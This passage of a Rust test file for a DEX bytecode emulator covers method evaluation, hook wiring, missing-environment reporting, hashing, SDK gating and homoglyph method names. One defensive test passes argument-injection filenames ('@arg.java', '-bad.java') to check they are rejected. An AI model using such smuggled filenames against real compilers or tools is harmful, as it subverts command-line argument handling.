        run.stdout
    );
    let val = dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap();
    assert_eq!(val, dexrs_plugin::WireValue::Int(42));

    // Original target DEX must remain byte-for-byte untouched!
    assert_eq!(std::fs::read(&target_dex).unwrap(), original_bytes);
}

#[cfg(feature = "vm")]
#[test]
fn eval_overlay_java_auto_compiles_and_executes_wired_hook() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-overlay-java");
    let Some(target_dex) = compile_java_to_dex(
        &scratch,
        "target",
        "Target.java",
        r#"
package target;
public class Target {
    public static int bad(int x) {
        throw new RuntimeException("unwired");
    }
    public static int run(int x) {
        return bad(x) + 1;
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let hook_java = scratch.join("Hook.java");
    std::fs::write(
        &hook_java,
        r"
package probe;
public class Hook {
    public static int good(int x) {
        return x * 10;
    }
}
",
    )
    .unwrap();

    let run = dexrs([
        "eval",
        target_dex.to_str().unwrap(),
        "--overlay",
        hook_java.to_str().unwrap(),
        "--wire",
        "Ltarget/Target;->bad(I)I=Lprobe/Hook;->good(I)I",
        "--method",
        "Ltarget/Target;->run(I)I",
        "--arg",
        "9",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run.code, 0, "stderr: {}", run.stderr);
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}",
        run.stdout
    );
    let val = dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap();
    assert_eq!(val, dexrs_plugin::WireValue::Int(91));

    // Also verify parity through ProjectManager + CliHookFactory (MCP/LSP backend) with inline JavaSource!
    #[cfg(feature = "server")]
    {
        use dexrs::commands::CliHookFactory;
        use dexrs::jdkhelper::JdkChoice;
        use dexrs_plugin::{EvalOverlay, EvalStatus, EvalWire, WireValue};
        use dexrs_server::{
            DiskCache, EvalMethodParams, EvalMethodTarget, ProjectManager, ProjectSpec,
        };
        use std::sync::Arc;
        use std::sync::atomic::AtomicBool;

        let mgr = ProjectManager::new(
            DiskCache::new(scratch.join("cache")),
            Arc::new(CliHookFactory::new(JdkChoice::Off)),
        )
        .unwrap();
        let mut spec = ProjectSpec::new(&target_dex);
        spec.project_file = Some(scratch.join("target.dexrs-project.json"));
        let summary = mgr.open_project(spec).unwrap();
        let cancel = AtomicBool::new(false);
        let report = mgr
            .eval_method_report(
                &summary.id,
                EvalMethodParams {
                    target: EvalMethodTarget::FullDescriptor("Ltarget/Target;->run(I)I".to_owned()),
                    args: vec![WireValue::Int(7)],
                    mocks: Vec::new(),
                    max_fuel: 100_000,
                    max_depth: 16,
                    use_jdk_helper: false,
                    trace_calls: false,
                    caller: None,
                    min_sdk: Some(21),
                    silent_logging: true,
                    wires: vec![EvalWire {
                        target_class: "Ltarget/Target;".to_owned(),
                        target_name: "bad".to_owned(),
                        target_descriptor: "(I)I".to_owned(),
                        replacement_class: "Lprobe/InlineHook;".to_owned(),
                        replacement_name: "good".to_owned(),
                        replacement_descriptor: "(I)I".to_owned(),
                    }],
                    overlays: vec![EvalOverlay::JavaSource {
                        filename: "InlineHook.java".to_owned(),
                        source: "package probe; public class InlineHook { public static int good(int x) { return x * 5; } }".to_owned(),
                    }],
                    ..EvalMethodParams::default()
                },
                &cancel,
            )
            .unwrap();
        assert_eq!(report.response.status, EvalStatus::Returned);
        assert_eq!(report.response.value, Some(WireValue::Int(36)));
    }
}

#[cfg(feature = "vm")]
#[test]
fn eval_overlay_refuses_class_name_collision_and_bad_magic() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-overlay-collide");
    let target_dex = scratch.join("target.dex");
    let collide_dex = scratch.join("collide.dex");
    let bad_dex = scratch.join("not-a-dex.dex");

    std::fs::write(&target_dex, build_single_int_return_dex(1)).unwrap();
    std::fs::write(&collide_dex, build_single_int_return_dex(2)).unwrap();
    std::fs::write(&bad_dex, b"NOT_A_DEX_FILE").unwrap();

    let run = dexrs([
        "eval",
        target_dex.to_str().unwrap(),
        "--overlay",
        collide_dex.to_str().unwrap(),
        "--method",
        "Lcom/example/ResUser;->getKeyId()I",
        "--no-jdk-helper",
    ]);
    assert_ne!(
        run.code, 0,
        "expected collision refusal, stdout: {}",
        run.stdout
    );
    assert!(
        run.stderr.contains("already exists in target APK") && run.stderr.contains("--wire"),
        "unexpected stderr: {}",
        run.stderr
    );

    let bad_run = dexrs([
        "eval",
        target_dex.to_str().unwrap(),
        "--overlay",
        bad_dex.to_str().unwrap(),
        "--method",
        "Lcom/example/ResUser;->getKeyId()I",
        "--no-jdk-helper",
    ]);
    assert_ne!(bad_run.code, 0);
    assert!(
        bad_run.stderr.contains("not a valid DEX file"),
        "unexpected stderr: {}",
        bad_run.stderr
    );
}

#[cfg(feature = "vm")]
#[test]
fn eval_silent_logging_and_missing_env_diagnostics() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-log-missing-env");
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for android.util.Log test");
        return;
    }
    let Some(dex) = compile_java_to_dex(
        &scratch,
        "logenv",
        "LogEnv.java",
        r#"
package probe;
import android.util.Log;
public class LogEnv {
    public static int withLog() {
        Log.d("TAG", "debug message");
        System.out.println("stdout message");
        return 123;
    }
    public static native String nativeSecret();
    public static String callNative() {
        return nativeSecret();
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let dex_s = dex.to_str().unwrap();

    // 1. Default silent logging succeeds with zero --mock!
    let ok_run = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lprobe/LogEnv;->withLog()I",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(ok_run.code, 0, "stderr: {}", ok_run.stderr);
    let parsed_ok = dexrs_plugin::json::JsonValue::parse_compact(ok_run.stdout.trim()).unwrap();
    assert_eq!(
        parsed_ok
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}",
        ok_run.stdout
    );
    assert_eq!(
        dexrs_plugin::WireValue::from_json(parsed_ok.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Int(123)
    );

    // 2. --no-silent-logging refuses on android.util.Log.d and populates missing_env!
    let strict_run = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lprobe/LogEnv;->withLog()I",
        "--no-silent-logging",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(strict_run.code, 0, "stderr: {}", strict_run.stderr);
    let parsed_strict =
        dexrs_plugin::json::JsonValue::parse_compact(strict_run.stdout.trim()).unwrap();
    assert_eq!(
        parsed_strict
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("refused"),
        "raw: {}",
        strict_run.stdout
    );
    let strict_env = parsed_strict.get("missing_env").unwrap().items();
    assert!(!strict_env.is_empty(), "raw: {}", strict_run.stdout);

    // 3. Unmodelled native method reports missing_env in both --json and human output!
    let nat_json = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lprobe/LogEnv;->callNative()Ljava/lang/String;",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(nat_json.code, 0, "stderr: {}", nat_json.stderr);
    let parsed_nat = dexrs_plugin::json::JsonValue::parse_compact(nat_json.stdout.trim()).unwrap();
    assert_eq!(
        parsed_nat
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("refused")
    );
    let env_items = parsed_nat.get("missing_env").unwrap().items();
    assert_eq!(env_items.len(), 1, "raw: {}", nat_json.stdout);
    assert_eq!(
        env_items[0]
            .get("kind")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("native_method")
    );
    assert_eq!(
        env_items[0]
            .get("name")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("nativeSecret")
    );
    assert!(
        env_items[0]
            .get("suggested_mock")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .unwrap()
            .contains("--mock")
    );

    let nat_human = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lprobe/LogEnv;->callNative()Ljava/lang/String;",
        "--no-jdk-helper",
    ]);
    assert_eq!(nat_human.code, 0, "stderr: {}", nat_human.stderr);
    assert!(
        nat_human.stdout.contains("missing_env:\n")
            && nat_human
                .stdout
                .contains("nativeSecret()Ljava/lang/String;")
            && nat_human.stdout.contains("suggest: --mock"),
        "human output:\n{}",
        nat_human.stdout
    );
}

#[cfg(feature = "vm")]
#[test]
fn eval_pure_rust_crc32_and_md5_without_jdk_helper() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-crc32-md5");
    let Some(dex) = compile_java_to_dex(
        &scratch,
        "hashes",
        "Hashes.java",
        r#"
package probe;
import java.security.MessageDigest;
import java.util.zip.CRC32;
public class Hashes {
    public static long crc32(byte[] data) {
        CRC32 c = new CRC32();
        c.update(data);
        return c.getValue();
    }
    public static byte[] md5(byte[] data) throws Exception {
        MessageDigest md = MessageDigest.getInstance("MD5");
        return md.digest(data);
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let dex_s = dex.to_str().unwrap();

    // CRC32("hello") = 0x3610a686 = 907060870
    let crc_run = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lprobe/Hashes;->crc32([B)J",
        "--arg",
        "bytes:hex:68656c6c6f",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(crc_run.code, 0, "stderr: {}", crc_run.stderr);
    let crc_json = dexrs_plugin::json::JsonValue::parse_compact(crc_run.stdout.trim()).unwrap();
    assert_eq!(
        crc_json
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}",
        crc_run.stdout
    );
    assert_eq!(
        dexrs_plugin::WireValue::from_json(crc_json.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Long(0x3610_a686)
    );

    // MD5("hello") = 5d41402abc4b2a76b9719d911017c592
    let md5_run = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lprobe/Hashes;->md5([B)[B",
        "--arg",
        "bytes:hex:68656c6c6f",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(md5_run.code, 0, "stderr: {}", md5_run.stderr);
    let md5_json = dexrs_plugin::json::JsonValue::parse_compact(md5_run.stdout.trim()).unwrap();
    assert_eq!(
        md5_json
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}",
        md5_run.stdout
    );
    let dexrs_plugin::WireValue::Array(dexrs_plugin::WireArray::Byte(signed)) =
        dexrs_plugin::WireValue::from_json(md5_json.get("value").unwrap()).unwrap()
    else {
        panic!("expected byte[] from md5");
    };
    let hex = signed.iter().fold(String::new(), |mut acc, &b| {
        use std::fmt::Write as _;
        let _ = write!(acc, "{:02x}", b as u8);
        acc
    });
    assert_eq!(hex, "5d41402abc4b2a76b9719d911017c592");
}

#[cfg(feature = "vm")]
#[test]
fn eval_min_sdk_enforces_api_gated_sha224_across_cli_and_server() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-min-sdk-sha224");
    let Some(dex) = compile_java_to_dex(
        &scratch,
        "sha224",
        "Sha224Probe.java",
        r#"
package probe;
import java.security.MessageDigest;
public class Sha224Probe {
    public static byte[] digest(byte[] data) throws Exception {
        MessageDigest md = MessageDigest.getInstance("SHA-224");
        return md.digest(data);
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let dex_s = dex.to_str().unwrap();

    // 1. CLI: min_sdk = 21 refuses SHA-224 (only confirmed from API 22).
    let run_21 = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lprobe/Sha224Probe;->digest([B)[B",
        "--arg",
        "bytes:hex:68656c6c6f",
        "--min-sdk",
        "21",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_21.code, 0, "stderr: {}", run_21.stderr);
    let json_21 = dexrs_plugin::json::JsonValue::parse_compact(run_21.stdout.trim()).unwrap();
    assert_eq!(
        json_21
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("refused"),
        "expected refusal at min_sdk=21, got: {}",
        run_21.stdout
    );

    // 2. CLI: min_sdk = 33 accepts SHA-224 and computes the exact 28-byte digest of "hello".
    let run_33 = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lprobe/Sha224Probe;->digest([B)[B",
        "--arg",
        "bytes:hex:68656c6c6f",
        "--min-sdk",
        "33",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_33.code, 0, "stderr: {}", run_33.stderr);
    let json_33 = dexrs_plugin::json::JsonValue::parse_compact(run_33.stdout.trim()).unwrap();
    assert_eq!(
        json_33
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "expected returned at min_sdk=33, got: {}",
        run_33.stdout
    );
    let dexrs_plugin::WireValue::Array(dexrs_plugin::WireArray::Byte(signed)) =
        dexrs_plugin::WireValue::from_json(json_33.get("value").unwrap()).unwrap()
    else {
        panic!("expected byte[] from sha224");
    };
    let hex = signed.iter().fold(String::new(), |mut acc, &b| {
        use std::fmt::Write as _;
        let _ = write!(acc, "{:02x}", b as u8);
        acc
    });
    assert_eq!(
        hex,
        "ea09ae9cc6768c50fcee903ed054556e5bfc8347907f12598aa24193"
    );

    // 3. ProjectManager + CliHookFactory: verify min_sdk propagation + ByClassAndName overlay entrypoint!
    #[cfg(feature = "server")]
    {
        use dexrs::commands::CliHookFactory;
        use dexrs::jdkhelper::JdkChoice;
        use dexrs_plugin::{EvalOverlay, EvalStatus, WireArray, WireValue};
        use dexrs_server::{
            DiskCache, EvalMethodParams, EvalMethodTarget, ProjectManager, ProjectSpec,
        };
        use std::sync::Arc;
        use std::sync::atomic::AtomicBool;

        let mgr = ProjectManager::new(
            DiskCache::new(scratch.join("cache")),
            Arc::new(CliHookFactory::new(JdkChoice::Off)),
        )
        .unwrap();
        let mut spec = ProjectSpec::new(&dex);
        spec.project_file = Some(scratch.join("sha224.dexrs-project.json"));
        let summary = mgr.open_project(spec).unwrap();
        let cancel = AtomicBool::new(false);

        let arg = WireValue::Array(WireArray::Byte(b"hello".iter().map(|&b| b as i8).collect()));
        let rep_21 = mgr
            .eval_method_report(
                &summary.id,
                EvalMethodParams {
                    target: EvalMethodTarget::FullDescriptor(
                        "Lprobe/Sha224Probe;->digest([B)[B".to_owned(),
                    ),
                    args: vec![arg.clone()],
                    mocks: Vec::new(),
                    max_fuel: 100_000,
                    max_depth: 16,
                    use_jdk_helper: false,
                    trace_calls: false,
                    caller: None,
                    min_sdk: Some(21),
                    silent_logging: true,
                    wires: Vec::new(),
                    overlays: Vec::new(),
                    ..EvalMethodParams::default()
                },
                &cancel,
            )
            .unwrap();
        assert_eq!(rep_21.response.status, EvalStatus::Refused);

        let rep_33 = mgr
            .eval_method_report(
                &summary.id,
                EvalMethodParams {
                    target: EvalMethodTarget::FullDescriptor(
                        "Lprobe/Sha224Probe;->digest([B)[B".to_owned(),
                    ),
                    args: vec![arg],
                    mocks: Vec::new(),
                    max_fuel: 100_000,
                    max_depth: 16,
                    use_jdk_helper: false,
                    trace_calls: false,
                    caller: None,
                    min_sdk: Some(33),
                    silent_logging: true,
                    wires: Vec::new(),
                    overlays: Vec::new(),
                    ..EvalMethodParams::default()
                },
                &cancel,
            )
            .unwrap();
        assert_eq!(rep_33.response.status, EvalStatus::Returned);

        // Execute an overlay entry method resolved via `ByClassAndName`!
        let ov_rep = mgr
            .eval_method_report(
                &summary.id,
                EvalMethodParams {
                    target: EvalMethodTarget::ByClassAndName {
                        class: "probe.OverlayEntry".to_owned(),
                        name: "compute".to_owned(),
                        descriptor: None,
                    },
                    args: vec![WireValue::Int(21)],
                    mocks: Vec::new(),
                    max_fuel: 100_000,
                    max_depth: 16,
                    use_jdk_helper: false,
                    trace_calls: false,
                    caller: None,
                    min_sdk: Some(33),
                    silent_logging: true,
                    wires: Vec::new(),
                    overlays: vec![EvalOverlay::JavaSource {
                        filename: "OverlayEntry.java".to_owned(),
                        source: "package probe; public class OverlayEntry { public static int compute(int x) { return x * 2; } }".to_owned(),
                    }],
                    ..EvalMethodParams::default()
                },
                &cancel,
            )
            .unwrap();
        assert_eq!(ov_rep.response.status, EvalStatus::Returned);
        assert_eq!(ov_rep.response.value, Some(WireValue::Int(42)));
    }
}

#[cfg(feature = "vm")]
#[test]
fn eval_java_file_overlay_redacts_source_lines_on_javac_error_and_rejects_bad_filenames() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-javac-redact");
    let target_dex = scratch.join("target.dex");
    std::fs::write(&target_dex, build_single_int_return_dex(7)).unwrap();
    let target_s = target_dex.to_str().unwrap();

    // 1. Invalid overlay filenames like `@arg.java` and `-bad.java` are rejected cleanly.
    for bad in ["@arg.java", "-bad.java"] {
        let p = scratch.join(bad);
        std::fs::write(&p, "class Bad {}").unwrap();
        let run = dexrs([
            "eval",
            target_s,
            "--overlay",
            p.to_str().unwrap(),
            "--method",
            "Lcom/example/ResUser;->getKeyId()I",
            "--no-jdk-helper",
        ]);
        assert_ne!(run.code, 0, "expected error for {bad}");
    }

    // 2. Broken JavaFile overlay does not leak raw source lines in javac error output.
    if find_test_d8().is_none()
        || !Command::new("javac")
            .arg("-version")
            .output()
            .is_ok_and(|o| o.status.success())
    {
        return;
    }
    let broken_java = scratch.join("BrokenSecret.java");
    std::fs::write(
        &broken_java,
        "public class BrokenSecret {\n    private static final String LEAK_ME = \"SUPER_SECRET_TOKEN_XYZ\"\n}\n",
    )
    .unwrap();
    let run = dexrs([
        "eval",
        target_s,
        "--overlay",
        broken_java.to_str().unwrap(),
        "--method",
        "Lcom/example/ResUser;->getKeyId()I",
        "--no-jdk-helper",
    ]);
    assert_ne!(run.code, 0);
    assert!(
        run.stderr.contains("BrokenSecret.java:") && run.stderr.contains("error:"),
        "expected diagnostic header, got:\n{}",
        run.stderr
    );
    assert!(
        !run.stderr.contains("SUPER_SECRET_TOKEN_XYZ"),
        "source line leaked into javac error:\n{}",
        run.stderr
    );
}

// ---------------------------------------------------------------------------
// Wave 11B-2: CLI `\uXXXX` escapes, homoglyph hints, and compile-only `dexrs.Vm` stub
// ---------------------------------------------------------------------------

#[cfg(feature = "vm")]
fn build_unicode_int_return_dex(class_desc: &str, method_name: &str, value: u32) -> Vec<u8> {
    let mut strings: Vec<&str> = vec!["I", "Ljava/lang/Object;", class_desc, method_name];
    strings.sort_by(|a, b| a.encode_utf16().cmp(b.encode_utf16()));
    strings.dedup();
    let idx_of = |needle: &str| -> u32 {
        strings
            .iter()
            .position(|&s| s == needle)
            .expect("string in table") as u32
    };
    let s_i = idx_of("I");
    let s_obj = idx_of("Ljava/lang/Object;");
    let s_cls = idx_of(class_desc);
    let s_method = idx_of(method_name);

    let mut type_string_idxs = vec![s_i, s_obj, s_cls];
    type_string_idxs.sort_unstable();
    type_string_idxs.dedup();
    let ty_of = |s_idx: u32| -> u32 {
        type_string_idxs
            .iter()
            .position(|&x| x == s_idx)
            .expect("type in table") as u32
    };
    let t_i = ty_of(s_i);
    let t_obj = ty_of(s_obj);
    let t_cls = ty_of(s_cls);

    let mut buf = vec![0u8; 0x70];

    let string_ids_off = buf.len() as u32;
    buf.resize(buf.len() + strings.len() * 4, 0);

    let type_ids_off = buf.len() as u32;
    for &s_idx in &type_string_idxs {
        buf.extend_from_slice(&s_idx.to_le_bytes());
    }

    let proto_ids_off = buf.len() as u32;
    buf.extend_from_slice(&s_i.to_le_bytes());
    buf.extend_from_slice(&t_i.to_le_bytes());
    buf.extend_from_slice(&0u32.to_le_bytes());

    let method_ids_off = buf.len() as u32;
    buf.extend_from_slice(&(t_cls as u16).to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());
    buf.extend_from_slice(&s_method.to_le_bytes());

    let class_defs_off = buf.len() as u32;
    buf.resize(buf.len() + 32, 0);

    let data_off = buf.len() as u32;

    while buf.len() % 4 != 0 {
        buf.push(0);
    }
    let code_off = buf.len() as u32;
    buf.extend_from_slice(&1u16.to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());
    buf.extend_from_slice(&0u32.to_le_bytes());
    buf.extend_from_slice(&4u32.to_le_bytes());
    buf.extend_from_slice(&0x0014u16.to_le_bytes()); // const v0, #+BBBBBBBB
    buf.extend_from_slice(&((value & 0xFFFF) as u16).to_le_bytes());
    buf.extend_from_slice(&((value >> 16) as u16).to_le_bytes());
    buf.extend_from_slice(&0x000Fu16.to_le_bytes()); // return v0

    let string_data_off = buf.len() as u32;
    for (idx, s) in strings.iter().enumerate() {
        let off = buf.len() as u32;
        let slot = (string_ids_off as usize) + idx * 4;
        buf[slot..slot + 4].copy_from_slice(&off.to_le_bytes());
        encode_uleb128(s.encode_utf16().count() as u32, &mut buf);
        buf.extend_from_slice(s.as_bytes());
        buf.push(0);
    }

    let class_data_off = buf.len() as u32;
    encode_uleb128(0, &mut buf);
    encode_uleb128(0, &mut buf);
    encode_uleb128(1, &mut buf);
    encode_uleb128(0, &mut buf);
    encode_uleb128(0, &mut buf);
    encode_uleb128(0x0009, &mut buf); // ACC_PUBLIC | ACC_STATIC
    encode_uleb128(code_off, &mut buf);

    let cd = class_defs_off as usize;
    buf[cd..cd + 4].copy_from_slice(&t_cls.to_le_bytes());
    buf[cd + 4..cd + 8].copy_from_slice(&0x0001u32.to_le_bytes());
    buf[cd + 8..cd + 12].copy_from_slice(&t_obj.to_le_bytes());
    buf[cd + 12..cd + 16].copy_from_slice(&0u32.to_le_bytes());
    buf[cd + 16..cd + 20].copy_from_slice(&0xFFFF_FFFFu32.to_le_bytes());
    buf[cd + 20..cd + 24].copy_from_slice(&0u32.to_le_bytes());
    buf[cd + 24..cd + 28].copy_from_slice(&class_data_off.to_le_bytes());
    buf[cd + 28..cd + 32].copy_from_slice(&0u32.to_le_bytes());

    while buf.len() % 4 != 0 {
        buf.push(0);
    }
    let map_off = buf.len() as u32;
    let map_items: &[(u16, u32, u32)] = &[
        (0x0000, 1, 0),
        (0x0001, strings.len() as u32, string_ids_off),
        (0x0002, type_string_idxs.len() as u32, type_ids_off),
        (0x0003, 1, proto_ids_off),
        (0x0005, 1, method_ids_off),
        (0x0006, 1, class_defs_off),
        (0x2001, 1, code_off),
        (0x2002, strings.len() as u32, string_data_off),
        (0x2000, 1, class_data_off),
        (0x1000, 1, map_off),
    ];
    buf.extend_from_slice(&(map_items.len() as u32).to_le_bytes());
    for &(ty, size, off) in map_items {
        buf.extend_from_slice(&ty.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&size.to_le_bytes());
        buf.extend_from_slice(&off.to_le_bytes());
    }

    let file_size = buf.len() as u32;
    let data_size = file_size - data_off;
    buf[0..8].copy_from_slice(b"dex\n035\0");
    buf[32..36].copy_from_slice(&file_size.to_le_bytes());
    buf[36..40].copy_from_slice(&0x70u32.to_le_bytes());
    buf[40..44].copy_from_slice(&0x1234_5678u32.to_le_bytes());
    buf[52..56].copy_from_slice(&map_off.to_le_bytes());
    buf[56..60].copy_from_slice(&(strings.len() as u32).to_le_bytes());
    buf[60..64].copy_from_slice(&string_ids_off.to_le_bytes());
    buf[64..68].copy_from_slice(&(type_string_idxs.len() as u32).to_le_bytes());
    buf[68..72].copy_from_slice(&type_ids_off.to_le_bytes());
    buf[72..76].copy_from_slice(&1u32.to_le_bytes());
    buf[76..80].copy_from_slice(&proto_ids_off.to_le_bytes());
    buf[88..92].copy_from_slice(&1u32.to_le_bytes());
    buf[92..96].copy_from_slice(&method_ids_off.to_le_bytes());
    buf[96..100].copy_from_slice(&1u32.to_le_bytes());
    buf[100..104].copy_from_slice(&class_defs_off.to_le_bytes());
    buf[104..108].copy_from_slice(&data_size.to_le_bytes());
    buf[108..112].copy_from_slice(&data_off.to_le_bytes());

    let mut a: u32 = 1;
    let mut b: u32 = 0;
    for &byte in &buf[12..] {
        a = (a + u32::from(byte)) % 65521;
        b = (b + a) % 65521;
    }
    let checksum = (b << 16) | a;
    buf[8..12].copy_from_slice(&checksum.to_le_bytes());
    buf
}

#[cfg(feature = "vm")]
#[test]
fn eval_cli_unicode_escape_and_homoglyph_suggestion() {
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-unicode-cli");
    let target_dex = scratch.join("unicode-target.dex");
    // Cyrillic 'е' = U+0435
    std::fs::write(
        &target_dex,
        build_unicode_int_return_dex("Lpkg/Target;", "\u{0435}ay", 42),
    )
    .unwrap();
    let dex_s = target_dex.to_str().unwrap();

    // 1. Pure ASCII `\u0435` escape in `--method` invokes the Cyrillic method!
    let run_full = dexrs([
        "eval",
        dex_s,
        "--method",
        r"Lpkg/Target;->\u0435ay()I",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_full.code, 0, "stderr: {}", run_full.stderr);
    let parsed_full = dexrs_plugin::json::JsonValue::parse_compact(run_full.stdout.trim()).unwrap();
    assert_eq!(
        parsed_full
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned")
    );
    assert_eq!(
        dexrs_plugin::WireValue::from_json(parsed_full.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Int(42)
    );

    // 2. Pure ASCII `\u0435` escape in `--class` + `--name` also succeeds!
    let run_by_name = dexrs([
        "eval",
        dex_s,
        "--class",
        "pkg.Target",
        "--name",
        r"\u0435ay",
        "--sig",
        "()I",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_by_name.code, 0, "stderr: {}", run_by_name.stderr);
    let parsed_name =
        dexrs_plugin::json::JsonValue::parse_compact(run_by_name.stdout.trim()).unwrap();
    assert_eq!(
        dexrs_plugin::WireValue::from_json(parsed_name.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::Int(42)
    );

    // 3. Typing Latin `eay` via `--method` prints the Cyrillic `\u0435ay` homoglyph suggestion!
    let miss_full = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lpkg/Target;->eay()I",
        "--no-jdk-helper",
    ]);
    assert_ne!(miss_full.code, 0);
    assert!(
        miss_full.stderr.contains("did you mean:")
            && miss_full.stderr.contains(r"Lpkg/Target;->\u0435ay()I")
            && miss_full.stderr.contains("(\"\u{0435}ay\")"),
        "unexpected stderr:\n{}",
        miss_full.stderr
    );

    // 4. Typing Latin `eay` via `--class` + `--name` prints the Cyrillic `\u0435ay` suggestion!
    let miss_name = dexrs([
        "eval",
        dex_s,
        "--class",
        "pkg.Target",
        "--name",
        "eay",
        "--no-jdk-helper",
    ]);
    assert_ne!(miss_name.code, 0);
    assert!(
        miss_name.stderr.contains("did you mean:")
            && miss_name.stderr.contains(r"Lpkg/Target;->\u0435ay()I")
            && miss_name.stderr.contains("(\"\u{0435}ay\")"),
        "unexpected stderr:\n{}",
        miss_name.stderr
    );
}

#[cfg(feature = "vm")]
#[test]
fn eval_java_overlay_compiles_with_dexrs_vm_stub_and_rejects_declaring_vm() {
    if find_test_d8().is_none()
        || !Command::new("javac")
            .arg("-version")
            .output()
            .is_ok_and(|o| o.status.success())
    {
        eprintln!("skipped: javac or d8 not available");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-vm-stub");
    let target_dex = scratch.join("unicode-target.dex");
    std::fs::write(
        &target_dex,
        build_unicode_int_return_dex("Lpkg/Target;", "\u{0435}ay", 42),
    )
    .unwrap();
    let dex_s = target_dex.to_str().unwrap();

    // 1. Pure ASCII `Driver.java` + second overlay `Helper.java` BOTH importing `dexrs.Vm`:
    // proves `stubs_classes/dexrs/Vm.class` is on javac's classpath, NEVER passed to `d8`,
    // and never collides across multiple overlays!
    let driver_java = scratch.join("Driver.java");
    std::fs::write(
        &driver_java,
        r#"package probe;
import dexrs.Vm;
public class Driver {
    public static int run() {
        return ((Integer) Vm.callStatic("Lpkg/Target;", "\\u0435ay", "()I")).intValue();
    }
}
"#,
    )
    .unwrap();

    let helper_java = scratch.join("Helper.java");
    std::fs::write(
        &helper_java,
        r#"package probe;
import dexrs.Vm;
public class Helper {
    public static Object peek() {
        return Vm.getStatic("Lpkg/Target;", "X", "I");
    }
}
"#,
    )
    .unwrap();

    let run = dexrs([
        "eval",
        dex_s,
        "--overlay",
        driver_java.to_str().unwrap(),
        "--overlay",
        helper_java.to_str().unwrap(),
        "--method",
        "Lprobe/Driver;->run()I",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run.code, 0, "stderr: {}", run.stderr);
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    let status = parsed
        .get("status")
        .and_then(dexrs_plugin::json::JsonValue::as_string)
        .unwrap();
    match status.as_str() {
        "returned" => {
            // Sibling `w11b-vm-bridge` intrinsic is active: assert exact return value!
            assert_eq!(
                dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap(),
                dexrs_plugin::WireValue::Int(42)
            );
        }
        "refused" => {
            // `Ldexrs/Vm;` intrinsic not yet wired: verify `Ldexrs/Vm;` was NOT baked into the
            // overlay DEX and surfaced cleanly as an unresolved call to `Ldexrs/Vm;->callStatic`.
            let env_items = parsed.get("missing_env").unwrap().items();
            assert!(
                env_items.iter().any(|item| {
                    item.get("class")
                        .and_then(dexrs_plugin::json::JsonValue::as_string)
                        .as_deref()
                        == Some("Ldexrs/Vm;")
                        && item
                            .get("name")
